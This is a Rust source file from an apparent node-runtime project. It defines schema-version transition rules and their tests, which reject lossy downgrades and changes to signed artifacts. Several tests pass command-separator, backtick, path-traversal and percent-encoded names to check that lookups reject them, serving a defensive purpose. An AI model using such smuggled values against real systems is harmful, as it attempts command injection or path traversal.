    ("trust_card_compare_cli", &[TRUST_CARD_COMPARE_CLI]),
    ("trust_card_diff_cli", &[TRUST_CARD_DIFF_CLI]),
    ("doctor_cli", &[DOCTOR_CLI]),
    (
        "doctor_workspace_pressure_cli",
        &[DOCTOR_WORKSPACE_PRESSURE_CLI],
    ),
];

const SCHEMA_TRANSITIONS: &[SchemaTransitionRule] = &[
    SchemaTransitionRule {
        family: "l1_proof_carrying_effects",
        from_version: L1_PROOF_CARRYING_EFFECTS,
        to_version: L1_PROOF_CARRYING_EFFECTS_V2,
        direction: TransitionDirection::Upgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::UnsignedEnvelope,
        owner_module: "crates/franken-node/src/ops/close_condition.rs",
        reader_surfaces: &[
            "ops::close_condition",
            "scripts/check_oracle_close_condition.py",
        ],
        notes: "Upgrades an empty-receipt v1 summary by adding receipt_chain_entries: []; rejects non-zero receipt summaries because cryptographic chain entries cannot be synthesized.",
    },
    SchemaTransitionRule {
        family: "l1_proof_carrying_effects",
        from_version: L1_PROOF_CARRYING_EFFECTS_V2,
        to_version: L1_PROOF_CARRYING_EFFECTS,
        direction: TransitionDirection::Downgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::UnsignedEnvelope,
        owner_module: "crates/franken-node/src/ops/close_condition.rs",
        reader_surfaces: &[
            "ops::close_condition",
            "scripts/check_oracle_close_condition.py",
        ],
        notes: "Downgrades v2 to v1 only when receipt_chain_entries is empty; rejects populated receipt chains as lossy.",
    },
    SchemaTransitionRule {
        family: "native_replay_capture",
        from_version: NATIVE_REPLAY_CAPTURE_V3,
        to_version: NATIVE_REPLAY_CAPTURE_V4,
        direction: TransitionDirection::Upgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::DetachedOriginalBytesPreserved,
        owner_module: "sdk/verifier/src/incident_native_capture.rs",
        reader_surfaces: &["sdk/verifier/src/incident_native_capture.rs"],
        notes: "Adds explicit empty workspace_scope: null and staged_output_dirs: [] fields.",
    },
    SchemaTransitionRule {
        family: "native_replay_capture",
        from_version: NATIVE_REPLAY_CAPTURE_V4,
        to_version: NATIVE_REPLAY_CAPTURE_V3,
        direction: TransitionDirection::Downgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::DetachedOriginalBytesPreserved,
        owner_module: "sdk/verifier/src/incident_native_capture.rs",
        reader_surfaces: &["sdk/verifier/src/incident_native_capture.rs"],
        notes: "Downgrades v4 to v3 only when workspace_scope is null/absent and staged_output_dirs is empty/absent.",
    },
    SchemaTransitionRule {
        family: "extension_registration_manifest",
        from_version: EXTENSION_REGISTRATION_MANIFEST_V1,
        to_version: EXTENSION_REGISTRATION_MANIFEST_V2,
        direction: TransitionDirection::Upgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::DetachedOriginalBytesPreserved,
        owner_module: "sdk/verifier/src/publisher_source.rs",
        reader_surfaces: &["sdk/verifier/src/publisher_source.rs"],
        notes: "Adds explicit provenance_chain: null and runtime_authority_ref: null fields.",
    },
    SchemaTransitionRule {
        family: "extension_registration_manifest",
        from_version: EXTENSION_REGISTRATION_MANIFEST_V2,
        to_version: EXTENSION_REGISTRATION_MANIFEST_V1,
        direction: TransitionDirection::Downgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::DetachedOriginalBytesPreserved,
        owner_module: "sdk/verifier/src/publisher_source.rs",
        reader_surfaces: &["sdk/verifier/src/publisher_source.rs"],
        notes: "Downgrades v2 to v1 only when provenance_chain and runtime_authority_ref are null/absent.",
    },
    SchemaTransitionRule {
        family: "native_session_forensics",
        from_version: NATIVE_SESSION_FORENSICS_V1,
        to_version: NATIVE_SESSION_FORENSICS_V2,
        direction: TransitionDirection::Upgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::DetachedOriginalBytesPreserved,
        owner_module: "sdk/verifier/src/native_session.rs",
        reader_surfaces: &["sdk/verifier/src/native_session.rs"],
        notes: "Adds explicit effect_journal_ref: null.",
    },
    SchemaTransitionRule {
        family: "native_session_forensics",
        from_version: NATIVE_SESSION_FORENSICS_V2,
        to_version: NATIVE_SESSION_FORENSICS_V3,
        direction: TransitionDirection::Upgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::DetachedOriginalBytesPreserved,
        owner_module: "sdk/verifier/src/native_session.rs",
        reader_surfaces: &["sdk/verifier/src/native_session.rs"],
        notes: "Adds explicit interruption_evidence: null.",
    },
    SchemaTransitionRule {
        family: "native_session_forensics",
        from_version: NATIVE_SESSION_FORENSICS_V3,
        to_version: NATIVE_SESSION_FORENSICS_V2,
        direction: TransitionDirection::Downgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::DetachedOriginalBytesPreserved,
        owner_module: "sdk/verifier/src/native_session.rs",
        reader_surfaces: &["sdk/verifier/src/native_session.rs"],
        notes: "Downgrades v3 to v2 only when interruption_evidence is null/absent.",
    },
    SchemaTransitionRule {
        family: "native_session_forensics",
        from_version: NATIVE_SESSION_FORENSICS_V2,
        to_version: NATIVE_SESSION_FORENSICS_V1,
        direction: TransitionDirection::Downgrade,
        lossless: true,
        signature_preservation: SignaturePreservation::DetachedOriginalBytesPreserved,
        owner_module: "sdk/verifier/src/native_session.rs",
        reader_surfaces: &["sdk/verifier/src/native_session.rs"],
        notes: "Downgrades v2 to v1 only when effect_journal_ref is null/absent.",
    },
];

pub fn all_schema_transitions() -> &'static [SchemaTransitionRule] {
    SCHEMA_TRANSITIONS
}

pub fn lookup_schema_transition(
    family: &str,
    from_version: &str,
    to_version: &str,
) -> Option<&'static SchemaTransitionRule> {
    SCHEMA_TRANSITIONS.iter().find(|rule| {
        rule.family == family && rule.from_version == from_version && rule.to_version == to_version
    })
}

fn known_versions_for_family(family: &str) -> Option<&'static [&'static str]> {
    TRANSITION_FAMILIES
        .iter()
        .chain(SIGNED_IMMUTABLE_FAMILIES.iter())
        .find_map(|(name, versions)| (*name == family).then_some(*versions))
}

fn is_signed_immutable_family(family: &str) -> bool {
    SIGNED_IMMUTABLE_FAMILIES
        .iter()
        .any(|(name, _)| *name == family)
}

fn extract_schema_version(value: &serde_json::Value) -> Result<&str, SchemaTransitionError> {
    let Some(obj) = value.as_object() else {
        return Err(SchemaTransitionError::NotAnObject);
    };
    let Some(version) = obj
        .get("schema_version")
        .and_then(serde_json::Value::as_str)
    else {
        return Err(SchemaTransitionError::AbsentSchemaVersion);
    };
    if version.trim().is_empty() {
        return Err(SchemaTransitionError::AbsentSchemaVersion);
    }
    Ok(version)
}

fn is_populated_field(value: Option<&serde_json::Value>) -> bool {
    match value {
        None | Some(serde_json::Value::Null) => false,
        Some(serde_json::Value::Array(items)) => !items.is_empty(),
        Some(serde_json::Value::Object(map)) => !map.is_empty(),
        Some(serde_json::Value::String(s)) => !s.is_empty(),
        Some(_) => true,
    }
}

/// Explicitly transition a JSON payload within `family` to `target_version`.
///
/// Rejects bare arrays, absent/unknown versions, unregistered transitions, lossy
/// downgrades, and in-place mutation of signed immutable artifacts.
pub fn transition_json_payload(
    family: &str,
    payload: &serde_json::Value,
    target_version: &str,
) -> Result<serde_json::Value, SchemaTransitionError> {
    let from_version = extract_schema_version(payload)?;
    let Some(known_versions) = known_versions_for_family(family) else {
        return Err(SchemaTransitionError::UnknownFamily {
            family: family.to_string(),
        });
    };
    if !known_versions.contains(&from_version) {
        return Err(SchemaTransitionError::UnknownSchemaVersion {
            family: family.to_string(),
            version: from_version.to_string(),
        });
    }
    if !known_versions.contains(&target_version) {
        return Err(SchemaTransitionError::UnknownSchemaVersion {
            family: family.to_string(),
            version: target_version.to_string(),
        });
    }
    if is_signed_immutable_family(family) {
        return Err(SchemaTransitionError::SignedArtifactMutationForbidden {
            family: family.to_string(),
            version: from_version.to_string(),
        });
    }
    if from_version == target_version {
        return Ok(payload.clone());
    }
    if lookup_schema_transition(family, from_version, target_version).is_none() {
        return Err(SchemaTransitionError::UnsupportedTransition {
            family: family.to_string(),
            from_version: from_version.to_string(),
            to_version: target_version.to_string(),
        });
    }

    let mut out = payload.clone();
    let Some(obj) = out.as_object_mut() else {
        return Err(SchemaTransitionError::NotAnObject);
    };

    match (family, from_version, target_version) {
        ("l1_proof_carrying_effects", L1_PROOF_CARRYING_EFFECTS, L1_PROOF_CARRYING_EFFECTS_V2) => {
            let total_receipts = obj
                .get("total_receipts")
                .and_then(serde_json::Value::as_u64)
                .ok_or_else(|| SchemaTransitionError::MalformedPayload {
                    reason: "l1_proof_carrying_effects v1 requires integer `total_receipts`"
                        .to_string(),
                })?;
            if total_receipts > 0 {
                return Err(SchemaTransitionError::LossyConversionRejected {
                    family: family.to_string(),
                    from_version: from_version.to_string(),
                    to_version: target_version.to_string(),
                    non_empty_fields: vec![
                        "total_receipts>0_without_receipt_chain_entries".to_string(),
                    ],
                });
            }
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(L1_PROOF_CARRYING_EFFECTS_V2.to_string()),
            );
            obj.insert(
                "receipt_chain_entries".to_string(),
                serde_json::Value::Array(Vec::new()),
            );
        }
        ("l1_proof_carrying_effects", L1_PROOF_CARRYING_EFFECTS_V2, L1_PROOF_CARRYING_EFFECTS) => {
            match obj.get("receipt_chain_entries") {
                Some(serde_json::Value::Array(entries)) if entries.is_empty() => {}
                Some(serde_json::Value::Array(_)) => {
                    return Err(SchemaTransitionError::LossyConversionRejected {
                        family: family.to_string(),
                        from_version: from_version.to_string(),
                        to_version: target_version.to_string(),
                        non_empty_fields: vec!["receipt_chain_entries".to_string()],
                    });
                }
                _ => {
                    return Err(SchemaTransitionError::MalformedPayload {
                        reason:
                            "l1_proof_carrying_effects v2 requires array `receipt_chain_entries`"
                                .to_string(),
                    });
                }
            }
            obj.remove("receipt_chain_entries");
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(L1_PROOF_CARRYING_EFFECTS.to_string()),
            );
        }
        ("native_replay_capture", NATIVE_REPLAY_CAPTURE_V3, NATIVE_REPLAY_CAPTURE_V4) => {
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(NATIVE_REPLAY_CAPTURE_V4.to_string()),
            );
            obj.entry("workspace_scope".to_string())
                .or_insert(serde_json::Value::Null);
            obj.entry("staged_output_dirs".to_string())
                .or_insert_with(|| serde_json::Value::Array(Vec::new()));
        }
        ("native_replay_capture", NATIVE_REPLAY_CAPTURE_V4, NATIVE_REPLAY_CAPTURE_V3) => {
            let mut populated = Vec::new();
            if is_populated_field(obj.get("workspace_scope")) {
                populated.push("workspace_scope".to_string());
            }
            if is_populated_field(obj.get("staged_output_dirs")) {
                populated.push("staged_output_dirs".to_string());
            }
            if !populated.is_empty() {
                return Err(SchemaTransitionError::LossyConversionRejected {
                    family: family.to_string(),
                    from_version: from_version.to_string(),
                    to_version: target_version.to_string(),
                    non_empty_fields: populated,
                });
            }
            obj.remove("workspace_scope");
            obj.remove("staged_output_dirs");
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(NATIVE_REPLAY_CAPTURE_V3.to_string()),
            );
        }
        (
            "extension_registration_manifest",
            EXTENSION_REGISTRATION_MANIFEST_V1,
            EXTENSION_REGISTRATION_MANIFEST_V2,
        ) => {
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(EXTENSION_REGISTRATION_MANIFEST_V2.to_string()),
            );
            obj.entry("provenance_chain".to_string())
                .or_insert(serde_json::Value::Null);
            obj.entry("runtime_authority_ref".to_string())
                .or_insert(serde_json::Value::Null);
        }
        (
            "extension_registration_manifest",
            EXTENSION_REGISTRATION_MANIFEST_V2,
            EXTENSION_REGISTRATION_MANIFEST_V1,
        ) => {
            let mut populated = Vec::new();
            if is_populated_field(obj.get("provenance_chain")) {
                populated.push("provenance_chain".to_string());
            }
            if is_populated_field(obj.get("runtime_authority_ref")) {
                populated.push("runtime_authority_ref".to_string());
            }
            if !populated.is_empty() {
                return Err(SchemaTransitionError::LossyConversionRejected {
                    family: family.to_string(),
                    from_version: from_version.to_string(),
                    to_version: target_version.to_string(),
                    non_empty_fields: populated,
                });
            }
            obj.remove("provenance_chain");
            obj.remove("runtime_authority_ref");
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(EXTENSION_REGISTRATION_MANIFEST_V1.to_string()),
            );
        }
        ("native_session_forensics", NATIVE_SESSION_FORENSICS_V1, NATIVE_SESSION_FORENSICS_V2) => {
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(NATIVE_SESSION_FORENSICS_V2.to_string()),
            );
            obj.entry("effect_journal_ref".to_string())
                .or_insert(serde_json::Value::Null);
        }
        ("native_session_forensics", NATIVE_SESSION_FORENSICS_V2, NATIVE_SESSION_FORENSICS_V3) => {
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(NATIVE_SESSION_FORENSICS_V3.to_string()),
            );
            obj.entry("interruption_evidence".to_string())
                .or_insert(serde_json::Value::Null);
        }
        ("native_session_forensics", NATIVE_SESSION_FORENSICS_V3, NATIVE_SESSION_FORENSICS_V2) => {
            if is_populated_field(obj.get("interruption_evidence")) {
                return Err(SchemaTransitionError::LossyConversionRejected {
                    family: family.to_string(),
                    from_version: from_version.to_string(),
                    to_version: target_version.to_string(),
                    non_empty_fields: vec!["interruption_evidence".to_string()],
                });
            }
            obj.remove("interruption_evidence");
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(NATIVE_SESSION_FORENSICS_V2.to_string()),
            );
        }
        ("native_session_forensics", NATIVE_SESSION_FORENSICS_V2, NATIVE_SESSION_FORENSICS_V1) => {
            if is_populated_field(obj.get("effect_journal_ref")) {
                return Err(SchemaTransitionError::LossyConversionRejected {
                    family: family.to_string(),
                    from_version: from_version.to_string(),
                    to_version: target_version.to_string(),
                    non_empty_fields: vec!["effect_journal_ref".to_string()],
                });
            }
            obj.remove("effect_journal_ref");
            obj.insert(
                "schema_version".to_string(),
                serde_json::Value::String(NATIVE_SESSION_FORENSICS_V1.to_string()),
            );
        }
        _ => {
            return Err(SchemaTransitionError::UnsupportedTransition {
                family: family.to_string(),
                from_version: from_version.to_string(),
                to_version: target_version.to_string(),
            });
        }
    }

    Ok(out)
}

/// Project a signed artifact into a target schema view while preserving the exact
/// original canonical bytes and SHA-256 digest untouched for signature verification.
pub fn project_signed_artifact_preserving_bytes(
    family: &str,
    original_canonical_bytes: &[u8],
    target_version: &str,
) -> Result<TransitionedSignedArtifact, SchemaTransitionError> {
    use sha2::{Digest, Sha256};

    let parsed: serde_json::Value =
        serde_json::from_slice(original_canonical_bytes).map_err(|err| {
            SchemaTransitionError::MalformedPayload {
                reason: format!("invalid signed artifact JSON: {err}"),
            }
        })?;
    let original_version = extract_schema_version(&parsed)?.to_string();
    let Some(known_versions) = known_versions_for_family(family) else {
        return Err(SchemaTransitionError::UnknownFamily {
            family: family.to_string(),
        });
    };
    if !known_versions.contains(&original_version.as_str()) {
        return Err(SchemaTransitionError::UnknownSchemaVersion {
            family: family.to_string(),
            version: original_version,
        });
    }
    if !known_versions.contains(&target_version) {
        return Err(SchemaTransitionError::UnknownSchemaVersion {
            family: family.to_string(),
            version: target_version.to_string(),
        });
    }

    let projected_view = if is_signed_immutable_family(family) {
        if original_version != target_version {
            return Err(SchemaTransitionError::UnsupportedTransition {
                family: family.to_string(),
                from_version: original_version,
                to_version: target_version.to_string(),
            });
        }
        parsed
    } else {
        transition_json_payload(family, &parsed, target_version)?
    };

    let digest = hex::encode(Sha256::digest(original_canonical_bytes));
    Ok(TransitionedSignedArtifact {
        family: family.to_string(),
        original_schema_version: original_version,
        target_schema_version: target_version.to_string(),
        original_canonical_bytes: original_canonical_bytes.to_vec(),
        original_bytes_sha256: format!("sha256:{digest}"),
        projected_view,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Maximum timing samples to prevent memory exhaustion in timing tests.
    const MAX_TIMING_SAMPLES: usize = 1000;

    /// Maximum test results per thread to prevent memory exhaustion in concurrent tests.
    const MAX_THREAD_RESULTS: usize = 1000;

    /// Maximum accumulated results to prevent memory exhaustion when collecting from all threads.
    const MAX_TOTAL_RESULTS: usize = 8000;

    /// Push item to vector with bounded capacity to prevent memory exhaustion.
    /// When capacity is exceeded, removes oldest entries to maintain the limit.
    fn push_bounded<T>(items: &mut Vec<T>, item: T, cap: usize) {
        if cap == 0 {
            items.clear();
            return;
        }
        if items.len() >= cap {
            let overflow = items.len().saturating_sub(cap).saturating_add(1);
            items.drain(0..overflow.min(items.len()));
        }
        items.push(item);
    }

    /// Extend vector with bounded capacity to prevent memory exhaustion.
    /// When capacity would be exceeded, removes oldest entries to maintain the limit.
    fn extend_bounded<T>(items: &mut Vec<T>, new_items: Vec<T>, cap: usize) {
        if cap == 0 {
            items.clear();
            return;
        }
        for item in new_items {
            push_bounded(items, item, cap);
        }
    }

    fn lookup(name: &str) -> Option<&'static str> {
        all_versions()
            .into_iter()
            .find_map(|(registered_name, version)| (registered_name == name).then_some(version))
    }

    fn is_semver_triplet(value: &str) -> bool {
        let mut parts = value.split('.');
        let Some(major) = parts.next() else {
            return false;
        };
        let Some(minor) = parts.next() else {
            return false;
        };
        let Some(patch) = parts.next() else {
            return false;
        };
        parts.next().is_none()
            && [major, minor, patch]
                .iter()
                .all(|part| !part.is_empty() && part.bytes().all(|byte| byte.is_ascii_digit()))
    }

    #[test]
    fn all_versions_returns_nonempty() {
        let versions = all_versions();
        assert!(!versions.is_empty());
    }

    #[test]
    fn all_versions_has_no_duplicate_names() {
        let versions = all_versions();
        let mut names: Vec<&str> = versions.iter().map(|(name, _)| *name).collect();
        names.sort();
        let before = names.len();
        names.dedup();
        assert_eq!(
            before,
            names.len(),
            "duplicate name found in all_versions()"
        );
    }

    #[test]
    fn all_versions_has_no_empty_values() {
        for (name, value) in all_versions() {
            assert!(!name.is_empty(), "empty name in all_versions()");
            assert!(
                !value.is_empty(),
                "empty value for {name} in all_versions()"
            );
        }
    }

    #[test]
    #[cfg(feature = "control-plane")]
    fn representative_runtime_and_connector_versions_match_authoritative_sources() {
        assert_eq!(
            NVERSION_ORACLE,
            crate::runtime::nversion_oracle::SCHEMA_VERSION
        );
        assert_eq!(
            N_VERSION_ORACLE,
            crate::connector::n_version_oracle::SCHEMA_VERSION
        );
        assert_eq!(
            DPOR_EXPLORATION,
            crate::control_plane::dpor_exploration::SCHEMA_VERSION
        );
    }

    #[test]
    fn representative_supply_chain_and_storage_versions_match_authoritative_sources() {
        assert_eq!(
            CRYPTO_SUITE_REGISTRY,
            crate::crypto::CRYPTO_SUITE_REGISTRY_SCHEMA
        );
        assert_eq!(
            EXTENSION_REGISTRY,
            crate::supply_chain::extension_registry::REGISTRY_VERSION
        );
        assert_eq!(
            EFFECT_RECEIPT,
            crate::runtime::effect_receipt::EFFECT_RECEIPT_SCHEMA
        );
        assert_eq!(STORAGE_MODEL, crate::storage::models::MODEL_SCHEMA_VERSION);
        assert_eq!(
            CONTENT_ADDRESSED_STORE,
            crate::storage::cas::CONTENT_ADDRESSED_STORE_SCHEMA
        );
    }

    #[test]
    #[cfg(all(feature = "admin-tools", feature = "advanced-features"))]
    fn representative_tool_versions_match_authoritative_sources() {
        assert_eq!(
            BENCHMARK_SUITE_SCORING,
            crate::tools::benchmark_suite::SCORING_FORMULA_VERSION
        );
        assert_eq!(
            BENCHMARK_SUITE_VERSION,
            crate::tools::benchmark_suite::SUITE_VERSION
        );
        assert_eq!(
            BENCHMARK_METHODOLOGY,
            crate::tools::benchmark_methodology::PUB_VERSION
        );
        assert_eq!(
            VERIFIER_BENCHMARK_RELEASES,
            crate::tools::verifier_benchmark_releases::SCHEMA_VERSION
        );
    }

    #[test]
    fn all_versions_contains_representative_required_keys() {
        assert_eq!(lookup("lane_scheduler"), Some(LANE_SCHEDULER));
        assert_eq!(lookup("control_lane_policy"), Some(CONTROL_LANE_POLICY));
        assert_eq!(lookup("n_version_oracle"), Some(N_VERSION_ORACLE));
        assert_eq!(
            lookup("compat_operation_contract"),
            Some(COMPAT_OPERATION_CONTRACT)
        );
        assert_eq!(lookup("vef_proof_generator"), Some(VEF_PROOF_GENERATOR));
        assert_eq!(
            lookup("adversary_corpus_record"),
            Some(ADVERSARY_CORPUS_RECORD)
        );
        assert_eq!(lookup("effect_receipt"), Some(EFFECT_RECEIPT));
        assert_eq!(
            lookup("content_addressed_store"),
            Some(CONTENT_ADDRESSED_STORE)
        );
        assert_eq!(lookup("crypto_suite_registry"), Some(CRYPTO_SUITE_REGISTRY));
        assert_eq!(lookup("extension_registry"), Some(EXTENSION_REGISTRY));
        assert_eq!(lookup("verify_cli_contract"), Some(VERIFY_CLI_CONTRACT));
    }

    #[test]
    fn lookup_rejects_unknown_empty_and_case_mismatched_names() {
        assert!(lookup("").is_none());
        assert!(lookup("does_not_exist").is_none());
        assert!(lookup("Lane_Scheduler").is_none());
        assert!(lookup("LANE_SCHEDULER").is_none());
    }

    #[test]
    fn lookup_rejects_near_miss_names_without_normalization() {
        assert!(lookup("lane-scheduler").is_none());
        assert!(lookup(" lane_scheduler").is_none());
        assert!(lookup("lane_scheduler ").is_none());
        assert!(lookup("lane_scheduler\0").is_none());
    }

    #[test]
    fn lookup_rejects_path_like_names_without_normalization() {
        for name in [
            "../lane_scheduler",
            "lane_scheduler/../verify_cli_contract",
            "runtime/lane_scheduler",
            "lane_scheduler\\verify_cli_contract",
        ] {
            assert!(lookup(name).is_none(), "path-like lookup matched: {name:?}");
        }
    }

    #[test]
    fn lookup_rejects_shell_metacharacter_names() {
        for name in [
            "lane_scheduler;verify_cli_contract",
            "lane_scheduler|verify_cli_contract",
            "`lane_scheduler`",
            "lane_scheduler&verify_cli_contract",
        ] {
            assert!(
                lookup(name).is_none(),
                "shell-like lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_unicode_and_control_character_names() {
        for name in [
            "lane_scheduler\n",
            "\tlane_scheduler",
            "lane_scheduler\u{200b}",
            "lané_scheduler",
        ] {
            assert!(
                lookup(name).is_none(),
                "non-canonical lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_display_and_constant_style_names() {
        for name in [
            "Lane Scheduler",
            "CONTROL LANE POLICY",
            "VEF Proof Generator",
            "VERIFY_CLI_CONTRACT",
        ] {
            assert!(
                lookup(name).is_none(),
                "display or constant-style lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn version_names_are_ascii_lower_snake_case() {
        for (name, _) in all_versions() {
            assert!(
                name.bytes()
                    .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'_'),
                "invalid registry name characters in {name:?}"
            );
            assert!(!name.starts_with('_'), "leading underscore in {name:?}");
            assert!(!name.ends_with('_'), "trailing underscore in {name:?}");
            assert!(!name.contains("__"), "empty name segment in {name:?}");
        }
    }

    #[test]
    fn version_names_do_not_contain_path_or_shell_separators() {
        for (name, _) in all_versions() {
            for forbidden in ['/', '\\', ';', '|', '&', '`', '.'] {
                assert!(
                    !name.contains(forbidden),
                    "registry name {name:?} contains forbidden separator {forbidden:?}"
                );
            }
        }
    }

    #[test]
    fn version_values_are_printable_ascii_without_whitespace_or_nul() {
        for (name, value) in all_versions() {
            assert!(value.is_ascii(), "non-ascii schema value for {name}");
            assert!(
                !value.bytes().any(|byte| byte.is_ascii_control()),
                "control byte in schema value for {name}"
            );
            assert!(
                !value.bytes().any(|byte| byte.is_ascii_whitespace()),
                "whitespace in schema value for {name}"
            );
            assert!(!value.contains('\0'), "nul byte in schema value for {name}");
        }
    }

    #[test]
    fn version_values_do_not_contain_path_or_shell_separators() {
        for (name, value) in all_versions() {
            // '/' is permitted: the `franken-node/<name>/vN` namespaced
            // convention is the canonical wire form for newer schema tags
            // (it appears verbatim in the golden JSON contracts). What stays
            // forbidden is anything that could escape a shell word or
            // traverse a path when a tag is embedded somewhere unexpected.
            for forbidden in ['\\', ';', '|', '&', '`', ' ', '\n'] {
                assert!(
                    !value.contains(forbidden),
                    "schema value for {name} contains forbidden separator {forbidden:?}"
                );
            }
            assert!(
                !value.contains(".."),
                "schema value for {name} must not contain traversal segments"
            );
        }
    }

    #[test]
    fn version_values_do_not_have_empty_dash_or_dot_segments() {
        for (name, value) in all_versions() {
            assert!(
                !value.starts_with('-'),
                "leading dash in schema value for {name}"
            );
            assert!(
                !value.ends_with('-'),
                "trailing dash in schema value for {name}"
            );
            assert!(
                !value.starts_with('.'),
                "leading dot in schema value for {name}"
            );
            assert!(
                !value.ends_with('.'),
                "trailing dot in schema value for {name}"
            );
            assert!(
                !value.contains("--"),
                "empty dash segment in schema value for {name}"
            );
            assert!(
                !value.contains(".."),
                "empty dot segment in schema value for {name}"
            );
        }
    }

    #[test]
    fn non_semver_schema_tags_are_not_misclassified_as_semver_triplets() {
        for (name, value) in [
            ("root_pointer_format", ROOT_POINTER_FORMAT),
            ("manifest", MANIFEST),
            ("extension_registry", EXTENSION_REGISTRY),
            ("security_trust_metrics", SECURITY_TRUST_METRICS),
            ("vef_execution_receipt", VEF_EXECUTION_RECEIPT),
            ("adversary_corpus_record", ADVERSARY_CORPUS_RECORD),
            ("counterfactual_replay_engine", COUNTERFACTUAL_REPLAY_ENGINE),
        ] {
            assert!(
                !is_semver_triplet(value),
                "{name} must remain a schema tag, not a semver-only triplet"
            );
        }
    }

    #[test]
    fn canonical_names_do_not_resolve_with_version_suffixes() {
        for name in [
            "lane_scheduler_v1",
            "control_lane_policy_v1_0",
            "vef_proof_generator_v1",
            "verify_cli_contract_3_0_0",
        ] {
            assert!(
                lookup(name).is_none(),
                "version-suffixed lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn intentional_aliases_are_explicitly_equal() {
        assert_eq!(TIME_TRAVEL, TIME_TRAVEL_ENGINE);
        assert_eq!(STAKING_GOVERNANCE, REGISTRY_STAKING_GOVERNANCE);
        assert_eq!(CLAIM_COMPILER, CLAIMS_CLAIM_COMPILER);
        assert_eq!(EVICTION_SAGA, REMOTE_EVICTION_SAGA);
    }

    #[test]
    fn unrelated_domains_do_not_collapse_to_same_schema_value() {
        assert_ne!(LANE_SCHEDULER, CONTROL_LANE_POLICY);
        assert_ne!(N_VERSION_ORACLE, NVERSION_ORACLE);
        assert_ne!(VEF_PROOF_GENERATOR, VEF_PROOF_SCHEDULER);
        assert_ne!(REPLAY_BUNDLE_POLICY, STORAGE_MODEL);
        assert_ne!(VERIFY_CLI_CONTRACT, VERIFIER_SDK_API);
    }

    #[test]
    fn semantic_version_values_remain_numeric_triplets() {
        for (name, value) in [
            ("verifier_sdk_api", VERIFIER_SDK_API),
            (
                "vef_constraint_compiler_version",
                VEF_CONSTRAINT_COMPILER_VERSION,
            ),
            ("vef_proof_generator_format", VEF_PROOF_GENERATOR_FORMAT),
            ("vef_sdk_integration_format", VEF_SDK_INTEGRATION_FORMAT),
            (
                "vef_sdk_integration_min_format",
                VEF_SDK_INTEGRATION_MIN_FORMAT,
            ),
            ("conformance_suite_version", CONFORMANCE_SUITE_VERSION),
            ("storage_model", STORAGE_MODEL),
            ("benchmark_suite_version", BENCHMARK_SUITE_VERSION),
            ("vef_perf_budget_gate", VEF_PERF_BUDGET_GATE),
            ("verify_cli_contract", VERIFY_CLI_CONTRACT),
        ] {
            let parts: Vec<&str> = value.split('.').collect();
            assert_eq!(parts.len(), 3, "{name} must be major.minor.patch");
            assert!(
                parts
                    .iter()
                    .all(|part| !part.is_empty() && part.bytes().all(|byte| byte.is_ascii_digit())),
                "{name} has a non-numeric semantic version segment"
            );
        }
    }

    #[test]
    fn semver_triplet_rejects_missing_patch_segment() {
        assert!(!is_semver_triplet("1.0"));
    }

    #[test]
    fn semver_triplet_rejects_extra_segment() {
        assert!(!is_semver_triplet("1.0.0.1"));
    }

    #[test]
    fn semver_triplet_rejects_empty_middle_segment() {
        assert!(!is_semver_triplet("1..0"));
    }

    #[test]
    fn semver_triplet_rejects_prefixed_major_segment() {
        assert!(!is_semver_triplet("v1.0.0"));
    }

    #[test]
    fn semver_triplet_rejects_whitespace_padded_value() {
        assert!(!is_semver_triplet(" 1.0.0 "));
    }

    #[test]
    fn semver_triplet_rejects_prerelease_suffix() {
        assert!(!is_semver_triplet("1.0.0-alpha"));
    }

    #[test]
    fn lookup_rejects_url_encoded_path_separators() {
        for name in [
            "lane_scheduler%2fverify_cli_contract",
            "lane_scheduler%5cverify_cli_contract",
            "%2elane_scheduler",
        ] {
            assert!(
                lookup(name).is_none(),
                "encoded separator lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_query_fragment_and_colon_suffixes() {
        for name in [
            "lane_scheduler?version=1",
            "lane_scheduler#latest",
            "lane_scheduler:latest",
        ] {
            assert!(
                lookup(name).is_none(),
                "decorated lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_boundary_and_empty_segment_underscore_names() {
        for name in [
            "_lane_scheduler",
            "lane_scheduler_",
            "lane__scheduler",
            "control__lane_policy",
        ] {
            assert!(
                lookup(name).is_none(),
                "malformed underscore lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_json_pointer_and_selector_names() {
        for name in [
            "/lane_scheduler",
            "versions[0]",
            "all_versions.0",
            "$.lane_scheduler",
        ] {
            assert!(
                lookup(name).is_none(),
                "selector-style lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_encoded_whitespace_and_nul_names() {
        for name in [
            "lane_scheduler%20",
            "lane_scheduler%09",
            "lane_scheduler%00",
            "lane_scheduler\\0",
        ] {
            assert!(
                lookup(name).is_none(),
                "encoded whitespace lookup unexpectedly matched: {name:?}"
            );
        }
    }

    #[test]
    fn lookup_rejects_percent_encoded_canonical_name_variants() {
        for name in [
            "lane%5fscheduler",
            "lane%5Fscheduler",
            "%6cane_scheduler",
